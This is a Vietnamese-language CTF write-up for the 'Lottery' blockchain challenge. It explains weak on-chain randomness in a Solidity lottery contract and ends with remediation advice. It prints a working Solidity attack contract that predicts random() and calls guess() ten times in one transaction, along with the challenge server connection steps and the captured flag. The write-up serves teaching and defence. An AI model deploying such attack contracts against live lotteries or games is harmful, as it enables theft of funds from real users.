---
title: "Lottery"
ctf_event: "CSS_CTF_2026"
category: "blockchain"
difficulty: "Easy"
points: 100
date: "2026-10-01"
operator: "r00tK1ngX"
flag: "CSSCTF{CSS{U5E_4_R4ND0M_FUNCT10N}}"
tags: [blockchain, smart-contract, solidity, weak-prng, insecure-randomness]
---

# 🚩 [WRITEUP] Lottery (BLOCKCHAIN)

## 01. TỔNG QUAN TÁC CHIẾN (EXECUTIVE SUMMARY)
> **Tóm tắt ngắn gọn**: Bài thi khai thác lỗ hổng kinh điển trong bảo mật Smart Contract trên máy ảo EVM: **On-Chain Pseudo-Randomness (Tạo số ngẫu nhiên yếu trên chuỗi)**. Hợp đồng thông minh `Lottery` sử dụng các biến trạng thái khối (`blockhash`, `block.timestamp`, `block.difficulty`) để tính số ngẫu nhiên, cho phép một hợp đồng độc hại đọc trước hoặc tính toán giá trị ngẫu nhiên chính xác trong cùng một transaction và gọi hàm `guess()` 10 lần liên tiếp để trở thành `winner`.
- **Mục tiêu**: Khiến biến `winner` trong `Lottery.sol` khác `address(0)`, từ đó `Setup.isSolved()` trả về `true` và kích hoạt cờ trên máy chủ CTF.
- **Lỗ hổng chính**: `SWC-120: Weak Sources of Randomness from Chain Attributes` kết hợp thiếu cơ chế rate-limit/per-block guard trong hàm `guess()`.

---

## 02. TRINH SÁT & MỔ XẺ MÃ NGUỒN (RECON & ROOT CAUSE ANALYSIS)
### A. Triage Ban Đầu (File & Checksec / HTTP Probing)
Dịch vụ kiểm tra cung cấp qua cổng Netcat:
```bash
nc 34.116.80.78 31338
# Gửi Action 1 và Ticket là Team Name: DTU_CTF
# Hệ thống cấp Private RPC Node (EVM Ethereum Fork), Private Key và địa chỉ Setup contract
```

### B. Mổ Xẻ Điểm Gãy Mã Nguồn / Logic
Xem xét hàm sinh số ngẫu nhiên tại `Lottery.sol`:
```solidity
function random() public view returns (uint256) {
    return uint256(
        keccak256(
            abi.encodePacked(
                blockhash(block.number - 1),
                block.timestamp,
                block.difficulty
            )
        )
    );
}
```

Và hàm dự đoán kết quả `guess()`:
```solidity
function guess(uint256 _guess) external {
    uint256 target = random() % 100;
    bool correct = _guess == target;

    if (correct) {
        streaks[msg.sender] += 1;
        if (streaks[msg.sender] >= STREAK_TO_WIN) {
            winner = msg.sender;
        }
    } else {
        streaks[msg.sender] = 0;
    }

    emit Guessed(msg.sender, target, correct);
}
```

- **Cơ chế lỗi**:
  1. Tất cả các tham số `blockhash(block.number - 1)`, `block.timestamp`, `block.difficulty` hoàn toàn tĩnh và xác định đối với mọi thao tác diễn ra trong **cùng một khối (block)**.
  2. Hàm `random()` được để ở chế độ `public view`, nghĩa là bất kỳ contract nào bên ngoài cũng có thể gọi trực tiếp để lấy kết quả.
  3. Hàm `guess()` không giới hạn 1 lần đoán / 1 block, và không kiểm tra `msg.sender == tx.origin`.
  4. Do đó, một Attack Contract triển khai trong cùng một block có thể truy vấn `lottery.random() % 100` rồi lặp `lottery.guess(target)` 10 lần liên tiếp trong một transaction duy nhất (Atomic Execution). Chuỗi thắng (`streaks`) sẽ lập tức đạt 10 và biến `winner` được gán bằng địa chỉ của Attack Contract.

---

## 03. TƯ DUY NGƯỜI RA ĐỀ (CHALLENGE AUTHOR MINDSET & INTENT)
> *Phần cốt lõi để nâng cấp tư duy: Hiểu người ra đề nghĩ gì khi thiết kế bài toán này.*

- 🎯 **Ý đồ cốt lõi của tác giả (Intended Vulnerability)**:
  - Giới thiệu khái niệm căn bản nhưng chí mạng trong Web3 Security: **EVM là một cỗ máy trạng thái đơn định (Deterministic State Machine)**. Trong EVM thuần túy, không có khái niệm ngẫu nhiên thực sự (True Randomness).
  - Tác giả muốn kiểm tra khả năng viết Smart Contract tấn công (Contract-to-Contract interaction), biên dịch và tương tác trực tiếp với RPC node qua Web3 / Solc.

- 🕳️ **Bẫy tâm lý & Rabbit Holes (Tác giả đã gài bẫy ta ở đâu?)**:
  - Người chơi chưa quen với EVM có thể lầm tưởng phải dự đoán thủ công qua script EOA từ bên ngoài (chạy 10 transactions riêng rẽ). Nhưng vì mỗi transaction có thể rơi vào block khác nhau với `timestamp` thay đổi, cách này dễ dẫn đến việc đoán sai và bị reset streak về 0.
  - Tên biến `block.difficulty` (trong Solidity 0.8.18+ là alias của `prevrandao`) khiến một số người nghĩ là không dự đoán trước được, nhưng thực chất trong cùng transaction context thì giá trị này là hằng số.

- ⚡ **Intended Solve vs Unintended Solve**:
  - **Intended**: Viết một Attack Contract giải quyết 10 chuỗi thắng ngay trong hàm `constructor` hoặc 1 transaction hàm `attack()`.

---

## 04. QUY TRÌNH KHAI THÁC CHI TIẾT (STEP-BY-STEP EXPLOITATION)
1. **Bước 1**: Kết nối Netcat `34.116.80.78:31338`, nhập ticket `DTU_CTF` để nhận RPC node, Private Key và địa chỉ `Setup` contract.
2. **Bước 2**: Đọc slot 0 của `Setup` contract để trích xuất địa chỉ của `Lottery` contract:
   $$\text{Lottery\_Addr} = \text{Storage}[\text{Setup}, 0]$$
3. **Bước 3**: Viết Attack Contract:
```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.19;

interface ILottery {
    function random() external view returns (uint256);
    function guess(uint256 _guess) external;
    function winner() external view returns (address);
}

contract Exploit {
    constructor(address _lottery) {
        ILottery lottery = ILottery(_lottery);
        uint256 target = lottery.random() % 100;
        for (uint256 i = 0; i < 10; i++) {
            lottery.guess(target);
        }
        require(lottery.winner() == address(this), "Exploit failed: winner not set");
    }
}
```
4. **Bước 4**: Biên dịch bằng `py-solc-x` (v0.8.19) và ký broadcast transaction khởi tạo `Exploit(lottery_addr)` với gas limit `2,000,000`.
5. **Bước 5**: Kiểm tra `Setup.isSolved() == true`. Kết nối lại Netcat chọn Option 3 để nhận chuỗi cờ `CSS{U5E_4_R4ND0M_FUNCT10N}` và bọc thành định dạng `CSSCTF{CSS{...}}`.

### 💻 PoC / Exploit Script Hoàn Chỉnh
Xem chi tiết tại [solve.py](file:///home/r00tK1ngX/CTFLab/CTFtime/events/CSS_CTF_2026/blockchain/lottery/solve.py).

---

## 05. CHIẾN LỢI PHẨM & CỜ ĐÃ CHIẾM ĐOẠT (FLAG CAPTURE)
```text
Flag Raw: CSS{U5E_4_R4ND0M_FUNCT10N}
Flag Final: CSSCTF{CSS{U5E_4_R4ND0M_FUNCT10N}}
Status: CORRECT / ACCEPTED on CTFd platform
```

---

## 06. KIẾN THỨC VÀ BÀI HỌC RÚT RA (KEY TAKEAWAYS & LESSONS LEARNED)
- 🧠 **Kỹ thuật mới học được**: 
  - Khai thác On-chain Insecure Randomness trong một khối transaction đơn nhất (Atomic batching).
  - Sử dụng constructor của Smart Contract tấn công để thực hiện trọn vẹn toàn bộ chuỗi exploit mà không cần gọi thêm transaction phụ.
- 🛠️ **Công cụ / Script cải tiến**:
  - Tự động hóa tương tác Netcat + EVM RPC node qua `pwntools`, `solcx`, và `web3.py`.
- ⚠️ **Sai lầm & Thời gian lãng phí**: 
  - Đảm bảo trích xuất đúng bytecode từ dictionary của `solcx.compile_source` khi file chứa cả `interface` và `contract`.

---

## 07. GÓC NHÌN PHÒNG THỦ (REMEDIATION & SECURE DESIGN)
- 🛡️ **Cách vá lỗi triệt để**: 
  - Tuyệt đối không dùng các thuộc tính block (`block.timestamp`, `block.number`, `blockhash`, `block.prevrandao`) để tạo số ngẫu nhiên cho các logic có thưởng/phạt hoặc nhạy cảm.
  - Sử dụng giải pháp Verifiable Random Function (VRF) từ bên thứ 3 ngoài chuỗi đã được chứng minh bảo mật, chẳng hạn như **Chainlink VRF**.
- 🔒 **Biện pháp phòng thủ nhiều lớp (Defense-in-Depth)**:
  - Nếu bắt buộc dùng commit-reveal on-chain, người chơi phải commit hash lựa chọn ở block $N$, và reveal ở block $N+k$ với secret key.
  - Thêm ràng buộc thời gian (cooldown) hoặc giới hạn 1 lần đoán trên mỗi block/mỗi địa chỉ để triệt tiêu tấn công flash/atomic contract.
